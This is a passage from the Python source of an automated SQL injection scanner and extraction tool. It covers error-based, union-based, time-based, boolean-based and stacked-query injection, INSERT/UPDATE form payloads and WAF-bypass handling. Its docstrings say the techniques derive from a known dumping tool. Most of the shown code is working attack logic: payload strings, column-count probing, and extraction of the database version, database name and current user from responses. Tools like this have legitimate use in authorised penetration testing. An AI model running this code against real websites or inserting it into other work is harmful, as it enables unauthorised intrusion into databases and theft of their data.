                            injection_point="post",
                        )
                        logger.info(f"POST injection SQLi! {action_url} param={param_name} dbms={dbms}")
                        results.append(result)
                        break
                
                except Exception as e:
                    logger.debug(f"POST injection error: {e}")
                    continue
        
        # ═══ v11: INSERT/UPDATE context payloads for store-like forms ═══
        # If standard heuristics didn't hit, try INSERT/UPDATE-specific payloads.
        # Registration, profile update, comment, feedback forms use INSERT/UPDATE,
        # not SELECT — standard breakout payloads fail in those contexts.
        if not results:
            _store_keywords = re.compile(
                r"(register|signup|sign.?up|profile|comment|feedback|contact|upload|"
                r"update|edit|settings|account|subscribe|review|message|post|create|"
                r"new|add|submit|save|checkout|order|booking|reservation)",
                re.I,
            )
            _is_store_form = bool(
                _store_keywords.search(action_url) or
                any(_store_keywords.search(p) for p in all_params.keys())
            )
            
            if _is_store_form:
                for param_name in ordered_params[:3]:  # Top 3 most promising params
                    for dbms_key, payloads in self.INSERT_UPDATE_ERROR_PAYLOADS.items():
                        for payload in payloads[:3]:  # Top 3 payloads per DBMS
                            try:
                                test_params = all_params.copy()
                                test_params[param_name] = str(test_params.get(param_name, "")) + payload
                                
                                if waf_name:
                                    bypasses = self._apply_waf_bypass(payload, waf_name)
                                    test_params[param_name] = str(all_params.get(param_name, "")) + bypasses[0]
                                
                                headers = {"User-Agent": self.user_agent}
                                
                                async with self.semaphore:
                                    if form["method"] == "POST":
                                        async with session.post(action_url, data=test_params,
                                                                headers=headers, allow_redirects=True,
                                                                ssl=False, proxy=self.proxy) as resp:
                                            body = await resp.text(errors="ignore")
                                    else:
                                        test_url = f"{action_url}?{urlencode(test_params)}"
                                        async with session.get(test_url, headers=headers,
                                                               allow_redirects=True, ssl=False,
                                                               proxy=self.proxy) as resp:
                                            body = await resp.text(errors="ignore")
                                
                                dbms = self._detect_dbms(body)
                                if dbms:
                                    extracted = self._extract_data(body)
                                    _result = SQLiResult(
                                        url=action_url,
                                        parameter=f"POST:{param_name}",
                                        vulnerable=True,
                                        injection_type="error",
                                        dbms=dbms,
                                        technique=f"INSERT/UPDATE context ({dbms_key})",
                                        payload_used=payload,
                                        confidence=0.85,
                                        injection_point="post",
                                        extracted_data=extracted,
                                    )
                                    logger.info(
                                        f"[SQLi][INSERT/UPDATE] {action_url} param={param_name} "
                                        f"dbms={dbms} context={dbms_key}"
                                    )
                                    results.append(_result)
                                    break  # Got a hit for this param
                            except Exception as e:
                                logger.debug(f"INSERT/UPDATE injection error: {e}")
                                continue
                        if results:
                            break  # Already found injection
                    if results:
                        break  # Already found injection
        
        return results

    async def _fetch(self, url: str, session: aiohttp.ClientSession) -> Tuple[str, float]:
        """Fetch a URL and return (body, response_time).
        
        Returns elapsed=-1.0 on timeout (sentinel — NOT a real timing value).
        Callers must check for elapsed < 0 before using timing comparisons.
        """
        try:
            async with self.semaphore:
                start = time.monotonic()
                async with session.get(url, allow_redirects=True, ssl=False, proxy=self.proxy) as resp:
                    body = await resp.text(errors="ignore")
                    elapsed = time.monotonic() - start
                    return body, elapsed
        except asyncio.TimeoutError:
            return "", -1.0  # Sentinel: timeout is NOT time-based SQLi evidence
        except Exception as e:
            logger.debug(f"Fetch error for {url}: {e}")
            return "", -1.0  # Sentinel: network error also not usable for timing

    def _detect_dbms(self, body: str) -> Optional[str]:
        """Detect DBMS from error messages in response body."""
        for dbms, patterns in self.DBMS_ERRORS.items():
            for pattern in patterns:
                if pattern.search(body):
                    return dbms
        return None

    def _extract_error_data(self, body: str) -> Dict[str, str]:
        """Extract version/db/user from error-based response."""
        data = {}
        
        # Extract version from FLOOR/RAND output (format: data1)
        version_match = re.search(r"Duplicate entry '(.+?)1' for key", body, re.I)
        if version_match:
            data["extracted"] = version_match.group(1)
        
        # Extract from EXTRACTVALUE/UPDATEXML (format: ~data~)
        extract_match = re.search(r"XPATH syntax error: '~(.+?)~'", body, re.I)
        if extract_match:
            data["extracted"] = extract_match.group(1)
        
        # MSSQL CONVERT error
        convert_match = re.search(r"Conversion failed when converting.*?value '(.+?)'", body, re.I)
        if convert_match:
            data["extracted"] = convert_match.group(1)
        
        # PostgreSQL CAST error
        cast_match = re.search(r'invalid input syntax for.*?"(.+?)"', body, re.I)
        if cast_match:
            data["extracted"] = cast_match.group(1)
        
        return data

    async def test_heuristic(self, url: str, session: aiohttp.ClientSession,
                              target_param: str = None) -> Tuple[bool, Optional[str], str]:
        """Quick heuristic test to check if parameter is injectable.
        
        v12: Two-phase detection:
          Phase 1 — DBMS error detection (original): inject quotes, look for SQL errors
          Phase 2 — Behavioral detection (NEW): compare response length/content when
                    injecting a single quote vs baseline. Catches blind/boolean/time targets
                    where errors are suppressed.
        
        Args:
            url: Target URL with query parameters
            session: aiohttp session
            target_param: If set, only test this parameter
        
        Returns:
            (is_injectable, dbms, parameter_name)
        """
        base, params = self._parse_url(url)
        if not params:
            return False, None, ""
        
        # Fetch baseline response
        baseline_body, baseline_time = await self._fetch(url, session)
        if not baseline_body:
            logger.debug(f"[Heuristic] No baseline response for {url[:80]}")
            return False, None, ""
        
        baseline_len = len(baseline_body)
        baseline_dbms = self._detect_dbms(baseline_body) if baseline_body else None
        
        # v12: Skip 404/error pages — probe URLs that don't hit real pages
        _lower_baseline = baseline_body[:3000].lower()
        _is_404 = any(sig in _lower_baseline for sig in (
            '404 not found', 'page not found', 'pagina niet gevonden',
            'seite nicht gefunden', 'page introuvable',
            '<title>404</title>', '"status":404', "'status': 404",
            'the page you requested', 'does not exist',
            'could not be found', 'cannot be found',
        ))
        if _is_404 and baseline_len < 15000:
            logger.debug(f"[Heuristic] Skip 404 page: {url[:80]}")
            return False, None, ""
        
        params_to_test = [target_param] if target_param and target_param in params else list(params.keys())
        
        for param_name in params_to_test:
            original_value = params[param_name][0] if isinstance(params[param_name], list) else params[param_name]
            
            # ── Phase 1: DBMS error detection (fast — 4 payloads) ──
            for payload in self.HEURISTIC_PAYLOADS[:4]:
                test_params = params.copy()
                test_params[param_name] = [str(original_value) + payload]
                test_url = self._build_url(base, test_params)
                
                body, _ = await self._fetch(test_url, session)
                if not body:
                    continue
                
                dbms = self._detect_dbms(body)
                if dbms:
                    if baseline_dbms == dbms:
                        logger.debug(f"[Heuristic] FP: {url[:60]} param={param_name} — "
                                     f"DBMS '{dbms}' already in baseline")
                        continue
                    logger.info(f"[Heuristic] DBMS error hit: {url[:80]} param={param_name} dbms={dbms}")
                    return True, dbms, param_name
            
            # ── Phase 2: Behavioral detection (v12 — catches blind injection) ──
            # Single quote injection — compare response to baseline
            test_params = params.copy()
            test_params[param_name] = [str(original_value) + "'"]
            quote_url = self._build_url(base, test_params)
            quote_body, quote_time = await self._fetch(quote_url, session)
            
            if quote_body:
                quote_len = len(quote_body)
                len_diff_pct = abs(quote_len - baseline_len) / max(baseline_len, 1)
                
                # Significant response difference when injecting a SINGLE quote
                # This strongly suggests the quote broke a SQL query
                if len_diff_pct > 0.15 and baseline_len > 500:
                    # Verify it's not just random page variation — double-check with
                    # a second baseline fetch
                    verify_body, _ = await self._fetch(url, session)
                    if verify_body:
                        verify_diff = abs(len(verify_body) - baseline_len) / max(baseline_len, 1)
                        if verify_diff < 0.05 and len_diff_pct > (verify_diff * 3 + 0.10):
                            logger.info(f"[Heuristic] Behavioral hit: {url[:80]} param={param_name} "
                                       f"baseline={baseline_len} quote={quote_len} diff={len_diff_pct:.1%}")
                            return True, None, param_name
                
                # Empty/near-empty response when baseline is substantial → server choked on quote
                if quote_len < 100 and baseline_len > 1000:
                    logger.info(f"[Heuristic] Empty response hit: {url[:80]} param={param_name} "
                               f"baseline={baseline_len} quote={quote_len}")
                    return True, None, param_name
                
                # Check for generic error indicators in injected response
                _quote_lower = quote_body[:3000].lower()
                _error_sigs = (
                    'internal server error', '500 internal', 'server error',
                    'syntax error', 'unexpected token', 'parse error',
                    'unclosed quotation', 'unterminated string',
                    'fatal error', 'exception', 'stack trace',
                    'odbc', 'oledb', 'sql syntax', 'query failed',
                )
                if any(sig in _quote_lower for sig in _error_sigs):
                    # Make sure the error text isn't in the baseline
                    if not any(sig in _lower_baseline for sig in _error_sigs):
                        logger.info(f"[Heuristic] Error signature hit: {url[:80]} param={param_name}")
                        return True, None, param_name
            
            logger.debug(f"[Heuristic] No injection indicators: {url[:60]} param={param_name}")
        
        return False, None, ""

    async def test_error_based(self, url: str, param_name: str, dbms: str,
                               session: aiohttp.ClientSession) -> Optional[SQLiResult]:
        """Test error-based SQL injection.
        
        Uses FLOOR/RAND for MySQL, CONVERT for MSSQL, CAST for PostgreSQL.
        
        Returns:
            SQLiResult if vulnerable, None otherwise
        """
        base, params = self._parse_url(url)
        payloads = list(self.ERROR_PAYLOADS.get(dbms, self.ERROR_PAYLOADS["mysql"]))
        
        # v7.0: Comprehensive prefix detection — all quoting and parenthesis contexts
        # The default payloads all start with ' — generate variants for every context:
        #   numeric (no quote), double-quote, single+paren, double-paren, dbl-quote+paren, etc.
        extra_prefixes = []
        for p in payloads[:6]:  # Generate variants for the first 6 payloads
            if p.startswith("'"):
                remainder = p[1:]  # Everything after the leading quote
                remainder2 = p[2:] if len(p) > 2 else ""
                # Numeric context (no quote) — e.g.  AND (SELECT ...)
                if remainder.startswith(" "):
                    extra_prefixes.append(remainder)
                # Double-quote context — e.g. " AND (SELECT ...)
                extra_prefixes.append('"' + remainder)
                # Single-paren close — e.g. ') AND (SELECT ...)
                extra_prefixes.append("') " + remainder2)
                # Double-paren close — e.g. ')) AND (SELECT ...)
                extra_prefixes.append("')) " + remainder2)
                # Triple-paren close — e.g. '))) AND (SELECT ...)
                extra_prefixes.append("'))) " + remainder2)
                # Double-quote + paren close — e.g. ") AND (SELECT ...)
                extra_prefixes.append('") ' + remainder2)
                # Double-quote + double-paren — e.g. ")) AND (SELECT ...)
                extra_prefixes.append('")) ' + remainder2)
                # Numeric + paren close — e.g. ) AND (SELECT ...)
                if remainder.startswith(" "):
                    extra_prefixes.append(") " + remainder2)
                    extra_prefixes.append(")) " + remainder2)
        
        # Append variants after the original payloads
        payloads.extend(extra_prefixes)
        
        for payload in payloads:
            test_params = params.copy()
            original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
            test_params[param_name] = [str(original) + payload]
            test_url = self._build_url(base, test_params)
            
            body, _ = await self._fetch(test_url, session)
            if not body:
                continue
            
            extracted = self._extract_error_data(body)
            if extracted:
                # v7.0: Detect the actual prefix used in this payload
                _detected_prefix = "'"
                _detected_suffix = "-- -"
                # Extract prefix from the payload itself
                if payload.startswith("')))"):
                    _detected_prefix = "')))"
                elif payload.startswith("'))"):
                    _detected_prefix = "'))"
                elif payload.startswith("')"):
                    _detected_prefix = "')"
                elif payload.startswith('")'):
                    _detected_prefix = '")'
                elif payload.startswith('"'):
                    _detected_prefix = '"'
                elif payload.startswith("'"):
                    _detected_prefix = "'"
                elif payload.startswith("))"):
                    _detected_prefix = "))"
                elif payload.startswith(")"):
                    _detected_prefix = ")"
                elif payload[0:1].isdigit() or payload.startswith(" "):
                    _detected_prefix = ""
                if "-- -" in payload:
                    _detected_suffix = "-- -"
                elif "--" in payload:
                    _detected_suffix = "--"
                elif "#" in payload:
                    _detected_suffix = "#"
                result = SQLiResult(
                    url=url,
                    parameter=param_name,
                    vulnerable=True,
                    injection_type="error",
                    dbms=dbms,
                    technique="FLOOR/RAND" if "FLOOR" in payload else
                             "EXTRACTVALUE" if "EXTRACTVALUE" in payload else
                             "UPDATEXML" if "UPDATEXML" in payload else
                             "CONVERT" if "CONVERT" in payload else
                             "CAST" if "CAST" in payload else "error",
                    payload_used=payload,
                    confidence=0.95,
                    prefix=_detected_prefix,
                    suffix=_detected_suffix,
                )
                
                val = extracted.get("extracted", "")
                if "version" in payload.lower() or "@@version" in payload.lower() or "banner" in payload.lower():
                    result.db_version = val
                elif "database" in payload.lower() or "db_name" in payload.lower() or "current_database" in payload.lower():
                    result.current_db = val
                elif "user" in payload.lower() or "system_user" in payload.lower():
                    result.current_user = val
                
                logger.info(f"Error-based SQLi found: {url} param={param_name} extracted={val}")
                return result
        
        return None

    async def test_union_based(self, url: str, param_name: str, dbms: str,
                                session: aiohttp.ClientSession) -> Optional[SQLiResult]:
        """Test union-based SQL injection with multiple prefix/suffix variants.
        
        Tests 8 injection styles derived from SQLi Dumper v8.5:
          1. String close: ' ... -- -
          2. Numeric: -1 ... -- -
          3. Float: 999999.9 ... (no suffix)
          4. Float-string balanced: 999999.9' ... AND '0'='0
          5. Float-string hash: 999999.9' ... AND '0'='0 #
          6. Double-quote: 999999.9" ... AND "0"="0
          7. Parenthesis: 999999.9) ... AND (0=0
          8. Float-string dash: 999999.9' ... AND '0'='0--
        
        Returns:
            SQLiResult if vulnerable, None otherwise
        """
        base, params = self._parse_url(url)
        
        # Get original response for comparison
        original_body, _ = await self._fetch(url, session)
        if not original_body:
            return None
        original_len = len(original_body)
        
        # 8 prefix/suffix variants — (prefix, suffix, is_numeric, description)
        UNION_STYLES = [
            ("'", "-- -", False, "string_close"),
            ("-1", "-- -", True, "numeric"),
            ("999999.9", "", True, "float_bare"),
            ("999999.9'", " AND '0'='0", False, "float_string_balanced"),
            ("999999.9'", " AND '0'='0 #", False, "float_string_hash"),
            ('999999.9"', ' AND "0"="0', False, "double_quote"),
            ("999999.9)", " AND (0=0", True, "parenthesis"),
            ("999999.9'", " AND '0'='0--", False, "float_string_dash"),
        ]
        
        # Step 1: Find column count with ORDER BY (try each prefix)
        column_count = 0
        working_prefix = "'"
        working_suffix = "-- -"
        working_style = "string_close"
        
        for pfx, sfx, is_num, style_name in UNION_STYLES:
            found_count = 0
            for i in range(1, 26):  # v10h: cap at 25 columns (was 50) — halves requests
                test_params = params.copy()
                original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
                
                if is_num:
                    test_params[param_name] = [f"{pfx} ORDER BY {i}{sfx}"]
                else:
                    test_params[param_name] = [f"{original}{pfx} ORDER BY {i}{sfx}"]
                    
                test_url = self._build_url(base, test_params)
                body, _ = await self._fetch(test_url, session)
                if not body:
                    continue
                
                # ORDER BY error = exceeded column count
                if any(p.search(body) for dbms_name, patterns in self.DBMS_ERRORS.items() 
                       for p in patterns) or "Unknown column" in body:
                    found_count = i - 1
                    break
                
                # Drastic response length change
                if abs(len(body) - original_len) > original_len * 0.5 and i > 1:
                    found_count = i - 1
                    break
            
            if found_count > 0:
                column_count = found_count
                working_prefix = pfx
                working_suffix = sfx
                working_style = style_name
                logger.info(f"ORDER BY found {column_count} columns with style={style_name} for {url}")
                break
        
        if column_count < 1:
            return None
        
        logger.info(f"Found {column_count} columns for {url} param={param_name}")
        
        # Step 2: Find injectable columns with UNION SELECT (using the working prefix/suffix)
        null_list = ["NULL"] * column_count
        # Use an ASCII marker string so it appears as readable text in UNION output.
        # Convert to hex literal for MySQL: 0x4d534331323334 → "MSC1234" when evaluated.
        marker_plain = f"msc{random.randint(10000, 99999)}"
        marker = f"0x{marker_plain.encode().hex()}"
        injectable_cols = []
        
        def _marker_reflected_not_in_error(body_text: str) -> bool:
            """Check if marker appears in the response body but NOT only inside error messages."""
            if not body_text or marker_plain not in body_text:
                return False
            # Strip out SQL error messages to see if marker still appears
            import re as _re
            cleaned = _re.sub(r'(?i)(error|warning|notice)[:\s].{0,500}', '', body_text)
            return marker_plain in cleaned
        
        # Determine if numeric-style injection (prefix replaces original value)
        is_numeric_prefix = working_style in ("numeric", "float_bare", "parenthesis")
        
        for col_idx in range(column_count):
            test_cols = null_list.copy()
            test_cols[col_idx] = f"CONCAT({marker},0x7e,{marker})"
            
            union_select = f" UNION ALL SELECT {','.join(test_cols)}"
            
            test_params = params.copy()
            original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
            
            if is_numeric_prefix:
                test_params[param_name] = [f"{working_prefix}{union_select}{working_suffix}"]
            else:
                test_params[param_name] = [f"{original}{working_prefix}{union_select}{working_suffix}"]
            
            test_url = self._build_url(base, test_params)
            body, _ = await self._fetch(test_url, session)
            if _marker_reflected_not_in_error(body):
                injectable_cols.append(col_idx)
        
        if not injectable_cols:
            # If the ORDER BY style worked but UNION didn't reflect, try other styles for UNION step only
            for pfx, sfx, is_num, style_name in UNION_STYLES:
                if pfx == working_prefix and sfx == working_suffix:
                    continue  # skip already-tried
                for col_idx in range(column_count):
                    test_cols = null_list.copy()
                    test_cols[col_idx] = f"CONCAT({marker},0x7e,{marker})"
                    
                    union_select = f" UNION ALL SELECT {','.join(test_cols)}"
                    
                    test_params = params.copy()
                    original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
                    
                    if is_num:
                        test_params[param_name] = [f"{pfx}{union_select}{sfx}"]
                    else:
                        test_params[param_name] = [f"{original}{pfx}{union_select}{sfx}"]
                    
                    test_url = self._build_url(base, test_params)
                    body, _ = await self._fetch(test_url, session)
                    if _marker_reflected_not_in_error(body):
                        injectable_cols.append(col_idx)
                
                if injectable_cols:
                    working_prefix = pfx
                    working_suffix = sfx
                    working_style = style_name
                    is_numeric_prefix = style_name in ("numeric", "float_bare", "parenthesis")
                    logger.info(f"UNION SELECT worked with alt style={style_name}")
                    break
        
        if not injectable_cols:
            return None
        
        logger.info(f"Injectable columns: {injectable_cols} for {url} style={working_style}")
        
        # Step 3: Extract basic info through injectable column
        result = SQLiResult(
            url=url,
            parameter=param_name,
            vulnerable=True,
            injection_type="union",
            dbms=dbms,
            technique=f"UNION ALL SELECT ({working_style})",
            column_count=column_count,
            injectable_columns=injectable_cols,
            confidence=0.90,
            prefix=working_prefix,
            suffix=working_suffix,
        )
        
        # Try to extract version, database, user
        injectable_col = injectable_cols[0]
        
        info_queries = {
            "mysql": [
                ("version()", "db_version"),
                ("database()", "current_db"),
                ("current_user()", "current_user"),
            ],
            "mssql": [
                ("@@version", "db_version"),
                ("DB_NAME()", "current_db"),
                ("SYSTEM_USER", "current_user"),
            ],
            "postgresql": [
                ("version()", "db_version"),
                ("current_database()", "current_db"),
                ("current_user", "current_user"),
            ],
            "oracle": [
                ("banner FROM v$version WHERE ROWNUM=1", "db_version"),
                ("SYS_CONTEXT('USERENV','DB_NAME') FROM dual", "current_db"),
                ("SYS_CONTEXT('USERENV','CURRENT_USER') FROM dual", "current_user"),
            ],
        }
        
        unique_start_plain = f"mds{random.randint(10000, 99999)}"
        unique_end_plain = f"mde{random.randint(10000, 99999)}"
        unique_start = f"0x{unique_start_plain.encode().hex()}"
        unique_end = f"0x{unique_end_plain.encode().hex()}"
        
        for query, attr in info_queries.get(dbms, info_queries["mysql"]):
            test_cols = null_list.copy()
            if dbms == "oracle":
                test_cols[injectable_col] = f"CONCAT(CONCAT({unique_start},0x7c),({query}))"
            else:
                test_cols[injectable_col] = f"CONCAT({unique_start},0x7c,({query}),0x7c,{unique_end})"
            
            union_select = f" UNION ALL SELECT {','.join(test_cols)}"
            test_params = params.copy()
            original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
            
            if is_numeric_prefix:
                test_params[param_name] = [f"{working_prefix}{union_select}{working_suffix}"]
            else:
                test_params[param_name] = [f"{original}{working_prefix}{union_select}{working_suffix}"]
            test_url = self._build_url(base, test_params)
            
            body, _ = await self._fetch(test_url, session)
            if body:
                match = re.search(rf"{re.escape(unique_start_plain)}\|(.+?)\|{re.escape(unique_end_plain)}", body)
                if match:
                    setattr(result, attr, match.group(1))
                    logger.info(f"Extracted {attr}: {match.group(1)}")
        
        result.payload_used = f"{working_prefix} UNION ALL SELECT ... {working_suffix}"
        return result

    async def test_time_based(self, url: str, param_name: str, 
                               session: aiohttp.ClientSession,
                               dbms_hint: str = "") -> Optional[SQLiResult]:
        """Test time-based blind SQL injection.
        
        Uses a multi-round approach:
          1. Measure baseline response time (clean URL)
          2. Inject SLEEP/WAITFOR payload, measure response time
          3. Confirm: re-test same payload to reduce false positives
          4. Verify: test with delay=0 to ensure normal speed returns
        
        v7.0: If dbms_hint is set, test that DBMS first. Skip remaining
        DBMS after first confirmed hit (short-circuit).
        
        Returns:
            SQLiResult if vulnerable, None otherwise
        """
        base, params = self._parse_url(url)
        delay = self.delay
        
        # Get baseline response time (average of 2 to reduce noise)
        _, baseline_time1 = await self._fetch(url, session)
        _, baseline_time2 = await self._fetch(url, session)
        if baseline_time1 < 0 and baseline_time2 < 0:
            return None  # Can't even reach the URL
        valid_baselines = [t for t in (baseline_time1, baseline_time2) if t >= 0]
        baseline_time = sum(valid_baselines) / len(valid_baselines) if valid_baselines else 0
        
        # v7.0: Reorder DBMS iteration — test hint first, then remaining
        _dbms_order = list(self.TIME_PAYLOADS.keys())
        if dbms_hint and dbms_hint in self.TIME_PAYLOADS:
            _dbms_order = [dbms_hint] + [d for d in _dbms_order if d != dbms_hint]
        
        for dbms in _dbms_order:
            payloads = self.TIME_PAYLOADS[dbms]
            # v7.0: Generate parenthesis-closed variants for each payload
            expanded_payloads = []
            for pt in payloads[:2]:  # Start with original first 2 per DBMS
                expanded_payloads.append(pt)
                if pt.startswith("'"):
                    # ') close
                    expanded_payloads.append("')" + pt[1:])
                    # ')) close
                    expanded_payloads.append("'))" + pt[1:])

            for payload_template in expanded_payloads:
                payload = payload_template.format(delay=delay)
                
                test_params = params.copy()
                original = test_params[param_name][0] if isinstance(test_params[param_name], list) else test_params[param_name]
                test_params[param_name] = [str(original) + payload]
                test_url = self._build_url(base, test_params)
                
                _, elapsed = await self._fetch(test_url, session)
                
                # Skip if timeout sentinel — a network timeout is NOT evidence of SLEEP
                if elapsed < 0:
                    continue
                
                # Response must be notably slower than baseline
                if elapsed >= delay * 0.8 and elapsed > baseline_time + (delay * 0.5):
                    # Confirm with a second test
                    _, elapsed2 = await self._fetch(test_url, session)
                    if elapsed2 < 0:
                        continue  # Timeout sentinel — skip
                    if elapsed2 >= delay * 0.7:
                        # Verification: test with delay=0 — should be fast
                        zero_payload = payload_template.format(delay=0)
                        zero_params = params.copy()
                        zero_params[param_name] = [str(original) + zero_payload]
                        zero_url = self._build_url(base, zero_params)
                        _, zero_elapsed = await self._fetch(zero_url, session)
                        
                        # If the zero-delay request is ALSO slow, the site is just slow
                        if zero_elapsed >= 0 and zero_elapsed >= delay * 0.5:
                            logger.debug(f"Time-based FP filter: delay=0 still took {zero_elapsed:.1f}s for {url}")
                            continue
                        
                        # v7.0: Detect prefix from working payload
                        _t_prefix = "'"
                        if payload_template.startswith("'))"):
                            _t_prefix = "'))"
                        elif payload_template.startswith("')"):
                            _t_prefix = "')"
                        elif payload_template.startswith('"'):
                            _t_prefix = '"'
                        elif payload_template.startswith("'"):
                            _t_prefix = "'"
                        elif payload_template.startswith(" ") or payload_template[0:1].isdigit():
                            _t_prefix = ""
                        
                        result = SQLiResult(
                            url=url,
                            parameter=param_name,
                            vulnerable=True,
                            injection_type="time",
                            dbms=dbms,
                            technique=f"Time-based blind ({delay}s delay)",
                            payload_used=payload,
                            confidence=0.80,
                            prefix=_t_prefix,
                            suffix="-- -" if "-- -" in payload else "--" if "--" in payload else "",
                        )
                        logger.info(f"Time-based SQLi found: {url} param={param_name} dbms={dbms} "
                                    f"baseline={baseline_time:.1f}s injected={elapsed:.1f}s+{elapsed2:.1f}s")
                        return result
        
        return None

    async def test_boolean_based(self, url: str, param_name: str,
                                  session: aiohttp.ClientSession) -> Optional[SQLiResult]:
        """Test boolean-based blind SQL injection.
        
        Compares responses between true/false conditions.
        v11: Multi-sample baseline + dynamic element stripping for accuracy.
        
        Returns:
            SQLiResult if vulnerable, None otherwise
        """
        base, params = self._parse_url(url)

        # v11: Strip dynamic elements (CSRF tokens, nonces, timestamps, analytics IDs)
        # that cause random length variance between any two requests
        _DYNAMIC_STRIP = re.compile(
            r'(?:csrf|nonce|token|timestamp|_ts|_t|cachebust|cb|rand|requestid|reqid|traceid)'
            r'["\s]*[:=]["\s]*["\']?[\w\-]{8,64}["\']?',
            re.I
        )

        def _normalize_body(body: str) -> str:
            """Strip known dynamic elements for stable comparison."""
            if not body:
                return ""
            body = _DYNAMIC_STRIP.sub('', body)
            # Strip inline timestamps like 1709654321 or 2026-03-05T...
            body = re.sub(r'\b\d{10,13}\b', '', body)
            body = re.sub(r'\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}[^\s"<]*', '', body)
            return body

        # v11: Multi-sample baseline — fetch 2 baselines and compute variance band
        original_body1, _ = await self._fetch(url, session)
        if not original_body1:
            return None
        original_body2, _ = await self._fetch(url, session)

        norm_orig1 = _normalize_body(original_body1)
        norm_orig2 = _normalize_body(original_body2 or original_body1)
        original_len = len(norm_orig1)
        # Baseline variance: natural jitter between two identical requests
        _baseline_variance = abs(len(norm_orig1) - len(norm_orig2)) / max(original_len, 1)
        # Dynamic threshold: must exceed baseline variance by meaningful margin
        _true_threshold = max(0.1, _baseline_variance * 2 + 0.05)
        _false_threshold = max(0.2, _baseline_variance * 3 + 0.10)
        
        # Test pairs: (true_condition, false_condition)
        # v7.0: Comprehensive prefix coverage — single/double/triple paren, double-quote+paren
        test_pairs = [
            ("' AND '1'='1", "' AND '1'='2"),
            (" AND 1=1", " AND 1=2"),
            ("' AND 1=1-- -", "' AND 1=2-- -"),
            (" AND 1=1-- -", " AND 1=2-- -"),
            ("') AND ('1'='1", "') AND ('1'='2"),
            # Double-quote context
            ('" AND "1"="1', '" AND "1"="2'),
            # Parenthesized — single, double, triple
            ("') AND 1=1-- -", "') AND 1=2-- -"),
            ("')) AND 1=1-- -", "')) AND 1=2-- -"),
            ("'))) AND 1=1-- -", "'))) AND 1=2-- -"),
            # Double-quote + parenthesis contexts
            ('") AND 1=1-- -', '") AND 1=2-- -'),
            ('")) AND 1=1-- -', '")) AND 1=2-- -'),
            # Numeric + parenthesis
            (") AND 1=1-- -", ") AND 1=2-- -"),
            (")) AND 1=1-- -", ")) AND 1=2-- -"),
            # OR-based (for pages that show data only on true)
            ("' OR 1=1-- -", "' OR 1=2-- -"),
            # LIKE-based
            ("' AND 1 LIKE 1-- -", "' AND 1 LIKE 2-- -"),
            # NULL comparison
            ("' AND 1 IS NOT NULL-- -", "' AND 1 IS NULL-- -"),
        ]
        
        for true_payload, false_payload in test_pairs:
            # Test true condition
            true_params = params.copy()
            original = true_params[param_name][0] if isinstance(true_params[param_name], list) else true_params[param_name]
            true_params[param_name] = [str(original) + true_payload]
            true_url = self._build_url(base, true_params)
            true_body, _ = await self._fetch(true_url, session)
            
            # Test false condition
            false_params = params.copy()
            false_params[param_name] = [str(original) + false_payload]
            false_url = self._build_url(base, false_params)
            false_body, _ = await self._fetch(false_url, session)
            
            if not true_body or not false_body:
                continue
            
            # v11: Normalize bodies before comparison
            norm_true = _normalize_body(true_body)
            norm_false = _normalize_body(false_body)
            true_len = len(norm_true)
            false_len = len(norm_false)
            
            # True response should be similar to original, false should differ
            true_diff = abs(true_len - original_len) / max(original_len, 1)
            false_diff = abs(false_len - original_len) / max(original_len, 1)
            
            if true_diff < _true_threshold and false_diff > _false_threshold:
                # v7.1: Content-similarity FP filter — WAF block pages return nearly
                # identical content for BOTH true and false payloads (they block both).
                # If true_body ≈ false_body (by length), it's likely a WAF uniform response.
                tf_diff = abs(true_len - false_len) / max(true_len, 1)
                if tf_diff < 0.05:
                    # true and false responses are nearly identical → WAF/generic error page
                    logger.debug(f"Boolean FP filter: true≈false ({true_len} vs {false_len}) "
                                f"for {param_name} — likely WAF block page, skipping")
                    continue
                
                # v7.1: Additional WAF signature check — look for common WAF fingerprints
                _lower_true = true_body[:2000].lower() if len(true_body) > 2000 else true_body.lower()
                _waf_sigs = ("cloudflare", "attention required", "access denied",
                            "403 forbidden", "blocked by", "security check",
                            "ddos protection", "just a moment", "challenge-platform")
                if any(sig in _lower_true for sig in _waf_sigs):
                    logger.debug(f"Boolean FP filter: WAF signature in response for {param_name}, skipping")
                    continue
                # v7.0: Detect prefix from the working true_payload
                _b_prefix = "'"
                if true_payload.startswith("')))"):
                    _b_prefix = "')))"
                elif true_payload.startswith("'))"):
                    _b_prefix = "'))"
                elif true_payload.startswith("')"):
                    _b_prefix = "')"
                elif true_payload.startswith('")))'):
                    _b_prefix = '")))' 
                elif true_payload.startswith('"))'):
                    _b_prefix = '"))'
                elif true_payload.startswith('")'):
                    _b_prefix = '")'
                elif true_payload.startswith('"'):
                    _b_prefix = '"'
                elif true_payload.startswith("'"):
                    _b_prefix = "'"
                elif true_payload.startswith(")))"):
                    _b_prefix = ")))"
                elif true_payload.startswith("))"):
                    _b_prefix = "))"
                elif true_payload.startswith(")"):
                    _b_prefix = ")"
                elif true_payload.startswith(" ") or true_payload[0:1].isdigit():
                    _b_prefix = ""
                result = SQLiResult(
                    url=url,
                    parameter=param_name,
                    vulnerable=True,
                    injection_type="boolean",
                    dbms=self._detect_dbms(true_body) or "unknown",
                    technique="Boolean-based blind",
                    payload_used=f"TRUE: {true_payload} | FALSE: {false_payload}",
                    confidence=0.70,
                    prefix=_b_prefix,
                    suffix="-- -" if "-- -" in true_payload else "--" if "--" in true_payload else "",
                )
                logger.info(f"Boolean-based SQLi found: {url} param={param_name} prefix={_b_prefix!r}")
                return result
        
        return None

    async def test_stacked_queries(self, url: str, param_name: str,
                                    session: aiohttp.ClientSession,
                                    dbms_hint: str = "") -> Optional[SQLiResult]:
        """Test stacked query (batched statement) injection.
        
        MSSQL and PostgreSQL support stacked queries via semicolons.
        Uses time-based verification to confirm execution.
        
        v7.0: If dbms_hint is set, test that DBMS first and skip remaining
        DBMS after first confirmed hit.
        """
        base, params = self._parse_url(url)
        delay = self.delay
        
        # v7.0: Reorder DBMS iteration — test hint first, then remaining
        _dbms_order = list(self.STACKED_PAYLOADS.keys())
        if dbms_hint and dbms_hint in self.STACKED_PAYLOADS:
            _dbms_order = [dbms_hint] + [d for d in _dbms_order if d != dbms_hint]
        
        for dbms in _dbms_order:
